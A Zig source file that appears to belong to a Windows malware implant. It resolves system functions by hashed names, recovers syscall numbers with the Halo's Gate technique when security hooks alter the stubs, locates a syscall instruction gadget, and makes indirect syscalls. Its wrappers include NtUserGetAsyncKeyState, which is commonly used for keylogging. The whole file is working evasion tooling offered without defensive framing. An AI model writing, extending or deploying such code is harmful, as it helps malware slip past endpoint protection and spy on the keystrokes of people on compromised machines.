const std = @import("std");
const common = @import("../common.zig");
const resolver = @import("../api/resolver.zig");
const hashes = @import("../definitions/HASHES.zig");
const dbg = common.dbg;

pub inline fn read_ssn(func: ?[*]const u8) ?u16 {
    const ptr = func orelse return null;
    if (ptr[0] == 0x4C and ptr[1] == 0x8B and ptr[2] == 0xD1 and ptr[3] == 0xB8) {
        return @as(u16, @intCast(ptr[4])) | (@as(u16, @intCast(ptr[5])) << 8);
    } else {
        return null;
    }
}

pub inline fn HalosGate(func_addr: [*]const u8) ?u16 {
    if (read_ssn(func_addr)) |ssn| return ssn;
    const distance: u16 = 32;
    var i: u16 = 1;
    while (i <= 500) : (i += 1) {
        if (read_ssn(func_addr + i * distance)) |ssn| return ssn - i;
        if (read_ssn(func_addr - i * distance)) |ssn| return ssn + i;
    }
    return null;
}

pub inline fn findSyscallGadget(func_addr: [*]const u8) ?usize {
    var i: usize = 0;
    while (i < 50) : (i += 1) {
        if (func_addr[i] == 0x0F and func_addr[i + 1] == 0x05) return @intFromPtr(func_addr + i);
    }
    return null;
}

extern fn DoSyscall(ssn: u16, gadget: usize, arg_count: usize, args_ptr: [*]const usize) usize;

pub inline fn callSyscall(comptime dll_hash: u32, comptime func_hash: u32, args: anytype) usize {
    const addr = resolver.resolveAPI(dll_hash, func_hash) orelse {
        // We can't use dbg here easily because it might cause recursion or other issues if dbg uses syscalls
        // But for debugging, let's try.
        return 0xC0000001;
    };
    const ssn = HalosGate(@ptrCast(addr)) orelse return 0xC0000002;
    const gadget_addr = findSyscallGadget(@ptrCast(addr)) orelse return 0xC0000003;

    // dbg("Syscall: SSN=0x{X}, Gadget=0x{X}", .{ssn, gadget_addr});

    const ArgType = @TypeOf(args);
    const arg_count = std.meta.fields(ArgType).len;

    var syscall_args: [12]usize = undefined;
    inline for (std.meta.fields(ArgType), 0..) |field, i| {
        if (i < 12) {
            const val = @field(args, field.name);
            syscall_args[i] = switch (@typeInfo(@TypeOf(val))) {
                .pointer, .optional => @intFromPtr(val),
                .int, .comptime_int => @as(usize, @intCast(val)),
                .@"enum" => @as(usize, @intCast(@intFromEnum(val))),
                .bool => if (val) 1 else 0,
                .error_set => @as(usize, @intCast(@intFromError(val))),
                else => |t| @compileError("Unsupported argument type: " ++ @tagName(t)),
            };
        }
    }

    return DoSyscall(ssn, gadget_addr, arg_count, &syscall_args);
}

pub fn NtQuerySystemInformation(system_info_class: u32, system_info: ?*anyopaque, system_info_len: u32, return_len: ?*u32) usize {
    return callSyscall(hashes.H_NTDLL, comptime hashes.additiveHash("NtQuerySystemInformation"), .{ system_info_class, system_info, system_info_len, return_len });
}

pub fn NtUserGetAsyncKeyState(vKey: i32) usize {
    return callSyscall(hashes.H_WIN32U, comptime hashes.additiveHash("NtUserGetAsyncKeyState"), .{ vKey });
}

